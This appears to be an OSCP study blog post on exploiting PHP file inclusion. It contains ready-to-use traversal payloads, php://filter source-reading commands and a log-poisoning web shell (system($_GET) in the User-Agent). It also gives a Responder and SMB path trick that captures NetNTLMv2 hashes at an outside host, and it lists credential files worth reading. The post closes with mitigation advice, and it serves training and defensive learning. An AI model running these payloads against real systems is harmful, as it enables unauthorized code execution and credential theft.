---
lang: en
title: "File inclusion: from reading a file to running code"
date: 2026-12-27 09:20:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, lfi, rfi, php]
description: "Tell path traversal from inclusion, read the source code, and check which conditions really allow code execution."
---

## When to use this

When a parameter looks like a file name or a path: `page`, `file`, `lang`, `template`, `view`, `download`. The first question is what the application does with the file.

## Quick commands

Look for a file that is always readable:

```text
?page=../../../../../../etc/passwd
?page=/etc/passwd
?page=....//....//....//....//etc/passwd
?page=..%252f..%252f..%252f..%252fetc%252fpasswd
?page=C:/Windows/win.ini
```

Read PHP source instead of running it. Try with and without the extension, since the application may add `.php` itself:

```bash
curl -s "http://10.10.10.10/index.php?page=php://filter/convert.base64-encode/resource=config" | grep -oE "[A-Za-z0-9+/=]{40,}" | base64 -d
curl -s "http://10.10.10.10/index.php?page=php://filter/convert.base64-encode/resource=config.php"
```

Test many paths and encodings at once:

```bash
ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -u "http://10.10.10.10/index.php?page=FUZZ" -ac
```

## How it works

Two different flaws give the same first result:

| | Path traversal | File inclusion |
|---|---|---|
| Typical function | `readfile`, `file_get_contents`, `send_file` | `include`, `require` |
| The content is | displayed | **executed** if it contains PHP |
| Languages | all | mostly PHP |
| How to tell | a `.php` file shows its source | a `.php` file shows its result |

Traversal alone does not run code, but reading is often enough: configuration files, SSH keys, and the source code that tells you the rest.

### What to read

| System | Files |
|---|---|
| Linux | `/etc/passwd`, `/proc/self/cmdline`, the site's virtual host file, `.env`, `config.php`, `~/.ssh/id_rsa` |
| Windows | `C:/Windows/win.ini`, `web.config`, `applicationHost.config`, `C:/Windows/Panther/Unattend.xml` |

Start from what you know. The virtual host file gives the web root, the web root gives the source, and the source gives the names of the other files.

### When an inclusion can run code

| Method | Condition |
|---|---|
| Uploaded file | the application stores any file of yours, even an image, and you know its path |
| Log file | the web account can read the log |
| PHP session | you control a value stored in the session |
| `data://`, `php://input`, remote URL | `allow_url_include=On`, off by default |
| Chain of PHP filters | your input is used whole, with nothing before it |

With a readable log, the request writes the code and the inclusion runs it:

```bash
curl -s -A '<?php system($_GET["c"]); ?>' http://10.10.10.10/
curl -s "http://10.10.10.10/index.php?page=/var/log/nginx/access.log&c=id"
```

Debian and Ubuntu packages usually leave Nginx logs readable by the web account, while Apache logs are reserved for the `adm` group. Send the payload **once**, with correct syntax: one PHP error left in the log breaks every later inclusion of that file.

### On a Windows server

A path to an SMB share makes the server authenticate to you. It gives a NetNTLMv2 response to crack or relay, even without code execution:

```bash
sudo responder -I tun0
curl -s "http://10.10.10.10/index.php?page=//10.10.14.5/share/x"
```

## Common mistakes

- **Not enough `../`.** Extra ones are harmless, missing ones fail in silence.
- **Null byte on a recent PHP.** `%00` has not worked since PHP 5.3.4. Use a filter instead.
- **Trying remote inclusion blindly.** Read `php.ini` first. A request that reaches your server without running code is a server-side request forgery, not a remote inclusion.
- **Relying on old recipes.** `/proc/self/environ` and the SSH log are rarely readable by the web account today.

## Detection and mitigation

- Never build a path from user input. Map a short identifier to a file from a fixed list.
- If a path is unavoidable, resolve it and check that it stays inside the expected folder.
- Keep `allow_url_include` off, set `open_basedir`, and store uploads outside the web root.
- Block outbound SMB. Alert on `../`, `php://` and their encoded forms in parameters.

## References

- [PHP: supported protocols and wrappers](https://www.php.net/manual/en/wrappers.php)
- [Synacktiv: PHP filter chains](https://www.synacktiv.com/en/publications/php-filters-chain-what-is-it-and-how-to-use-it)
- [CWE-98: PHP Remote File Inclusion](https://cwe.mitre.org/data/definitions/98.html)
